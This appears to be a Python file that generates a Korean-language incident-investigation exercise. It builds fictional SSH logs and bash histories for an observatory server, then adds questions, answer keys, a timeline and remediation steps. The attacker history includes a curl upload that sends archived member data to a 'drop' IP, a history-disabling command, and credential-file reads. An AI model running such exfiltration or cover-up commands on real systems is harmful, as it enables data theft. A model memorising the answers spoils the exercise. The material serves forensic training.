"""사고 조사 연습의 쉰세 번째 사건: 천문대의 서버. 한 박자 일찍 친 비밀번호가 명령 기록에 남았고, 다른 계정으로 들어온 사람이 그 파일을 읽었다."""

from datetime import datetime, timedelta, timezone

KST = timezone(timedelta(hours=9))
THIEF, DROP, HOME = "198.51.100.61", "203.0.113.150", "192.0.2.14"
TYPED = "Dark!Sky" + "2028"


def _ts(day, clock):
    hour, minute, second = map(int, clock.split(":"))
    return int(datetime(2028, 3, day, hour, minute, second, tzinfo=KST).timestamp())


def _history(rows):
    return "".join(f"#{_ts(day, clock)}\n{line}\n" for day, clock, line in rows)


def _login():
    rows, pid = [f"Mar 28 09:02:44 dome sshd[2101]: Accepted password for lab from {HOME} port 50112 ssh2"], 2300
    for n in range(14):
        who = ("admin", "test", "guest")[n % 3] if n < 12 else "guest"
        rows.append(f"Mar 29 02:{11 + n // 6}:{(n % 6) * 9 + 3:02} dome sshd[{pid + n}]: Failed password for {'invalid user ' if who != 'guest' else ''}{who} from {THIEF} port {41000 + n * 7} ssh2")
    rows += [f"Mar 29 02:14:10 dome sshd[2330]: Accepted password for guest from {THIEF} port 41202 ssh2", f"Mar 29 02:21:37 dome sshd[2391]: Accepted password for dana from {THIEF} port 41377 ssh2",
             f"Mar 29 09:05:12 dome sshd[2502]: Accepted password for lab from {HOME} port 50377 ssh2"]
    return "\n".join(rows) + "\n"


LAB = _history([(27, "09:04:10", "cd /srv/dome"), (27, "09:04:31", "python3 plan_night.py --date 2028-03-27"), (27, "18:40:02", "ls -lh /srv/dome/images"), (28, "09:03:20", "ssh dana@localhost"), (28, "09:03:22", TYPED),
                (28, "09:03:40", "ssh dana@localhost"), (28, "09:20:15", "tail -n 50 /var/log/dome.log"), (28, "17:55:48", "exit")])
GUEST = _history([(29, "02:14:32", "id"), (29, "02:14:35", "uname -a"), (29, "02:14:51", "cat /etc/passwd"), (29, "02:15:20", "sudo -l"), (29, "02:15:44", "ps aux"), (29, "02:16:30", "ls -la /home/*"),
                  (29, "02:17:05", "cat /home/dana/.bash_history"), (29, "02:17:12", "cat /home/lab/.bash_history"), (29, "02:21:20", "exit")])
DANA = _history([(28, "09:04:02", "cd /srv/members"), (28, "09:15:33", "python3 send_newsletter.py"), (28, "09:18:09", "exit"),
                 (29, "02:21:58", "cd /srv/members"), (29, "02:22:40", "tar czf /tmp/m.tgz /srv/members"), (29, "02:23:16", f"curl -T /tmp/m.tgz http://{DROP}/in/"), (29, "02:24:01", "unset HISTFILE")])
HOMES = """\
$ ls -l /home/*/.bash_history
-rw------- 1 dana  dana    412 Mar 29 02:24 /home/dana/.bash_history
-rw------- 1 guest guest   317 Mar 29 02:21 /home/guest/.bash_history
-rw-r--r-- 1 lab   lab     288 Mar 28 17:55 /home/lab/.bash_history
"""
CLUES = [
    ("단서 1. 서버의 로그인 기록", f"서버의 시계는 한국 시각입니다. `{HOME}`은 천문대 사무실입니다.", _login(), "login_log"),
    ("단서 2. guest 계정의 명령 기록", "견학 온 학생들이 쓰던 계정입니다. 지난가을 뒤로는 쓴 사람이 없습니다. `#`으로 시작하는 줄은 명령을 친 시각입니다.", GUEST, "history_log"),
    ("단서 3. lab 계정의 명령 기록", "관측 담당 직원들이 함께 쓰는 계정입니다.", LAB, "history_log"),
    ("단서 4. dana 계정의 명령 기록", "회원 소식지를 보내는 단아 님의 계정입니다. 후원 회원의 이름과 주소가 `/srv/members`에 있습니다. 단아 님은 28일 저녁부터 29일 아침까지 잤다고 합니다.", DANA, "history_log"),
    ("단서 5. 명령 기록 파일의 권한", "29일 아침에 확인했습니다.", HOMES, ""),
]
QUESTIONS = [
    ("비밀번호를 맞혀서 가장 먼저 뚫린 계정은?", ["guest"], "단서 1에서 여러 번 틀린 뒤 성공한 줄을 찾으세요.", "쓰는 사람이 없는 계정이라 이상한 일이 있어도 알아챌 사람이 없었습니다."),
    ("도구는 guest의 첫 명령을 3월 28일 17:14로 보여 줍니다. 단서 1의 서버 시계로는 몇 시 몇 분인가요?", ["02:14", "2:14", "02:14:32", "3월 29일 02:14", "오전 2시 14분"], "명령 기록의 숫자는 세계 표준시로 센 초입니다. 한국은 아홉 시간 빠릅니다.", "기록마다 시계가 다릅니다. 맞추지 않고 견주면, 로그인하기 아홉 시간 전에 명령을 쳤다는 이상한 결론이 나옵니다."),
    ("그 사람이 dana의 비밀번호를 알아낸 파일의 경로는?", ["/home/lab/.bash_history"], "단서 2에서 읽으려 한 파일 두 개 가운데, 단서 5의 권한으로 정말 읽을 수 있었던 것은 어느 쪽인가요?", "dana의 기록은 본인만 읽을 수 있었습니다. lab의 기록은 서버의 누구나 읽을 수 있었습니다."),
    ("그 파일의 몇 번째 줄에 비밀번호가 있나요?", ["10", "10번째", "10행", "10번째 줄"], "단서 3을 도구로 살펴보세요. `#`으로 시작하는 줄도 셉니다.", "`ssh`가 비밀번호를 묻기 전에 접속이 끊겼고, 직원은 화면을 보지 않고 쳤습니다. 셸은 그것을 명령으로 알고 적었습니다."),
    ("dana로 들어올 때 비밀번호를 몇 번 틀렸나요?", ["0", "0번", "없음", "한 번도"], "단서 1에서 dana의 실패를 찾아보세요.", "한 번에 맞혔습니다. 틀린 횟수만 세는 경고는 이런 로그인을 알려 주지 않습니다. 처음 보는 주소에서 들어온 것을 알려야 합니다."),
    ("회원 자료를 보낸 곳의 IP 주소는?", [DROP], "단서 4의 새벽에 친 명령을 보세요.", "들어온 주소와 다릅니다. 두 주소 모두 막고 신고할 때 함께 적습니다."),
    ("그 사람이 마지막으로 남긴 명령은? 그대로 적으세요.", ["unset HISTFILE"], "단서 4의 마지막 줄입니다.", "이 뒤에 한 일은 여기에 남지 않습니다. 자료를 보낸 것으로 끝이었다고 단정하면 안 됩니다."),
]
STORY = [("지난가을", "견학용으로 만든 guest 계정을 지우지 않고 둡니다. 비밀번호도 짧은 그대로입니다."), ("28일 09:03", "관측 직원이 비밀번호를 한 박자 일찍 칩니다. 명령 기록에 비밀번호가 한 줄로 남습니다."),
         ("29일 02:14", "누군가 흔한 이름을 차례로 넣어 보다가 guest로 들어옵니다."), ("02:17", "다른 사람들의 명령 기록을 읽어 봅니다. 하나가 열립니다."), ("02:21", "dana로 한 번에 들어옵니다."), ("02:23", "회원 자료를 묶어 보내고, 기록을 끕니다.")]
TODO = ["dana와 lab의 비밀번호를 바꾸고, guest 계정을 지웁니다. 같은 비밀번호를 다른 곳에서도 쓰는지 물어봅니다.", "모든 계정의 `.bash_history`와 집 폴더를 본인만 읽게 합니다(`chmod 700 /home/*`).", "SSH는 비밀번호 대신 열쇠로만 들어오게 합니다(`PasswordAuthentication no`). 그러면 잘못 친 비밀번호도, 맞힌 비밀번호도 소용이 없습니다.",
        "비밀번호를 명령 자리에 쳤다면 부끄러운 일이 아니라 바로 바꿀 일이라고 알려 둡니다.", "`unset HISTFILE` 뒤에 한 일은 알 수 없으므로 서버를 새로 만들고, 앞으로는 실행 기록을 다른 컴퓨터로 보냅니다.", "후원 회원의 자료가 나갔으니 정해진 기한 안에 신고하고 알립니다."]
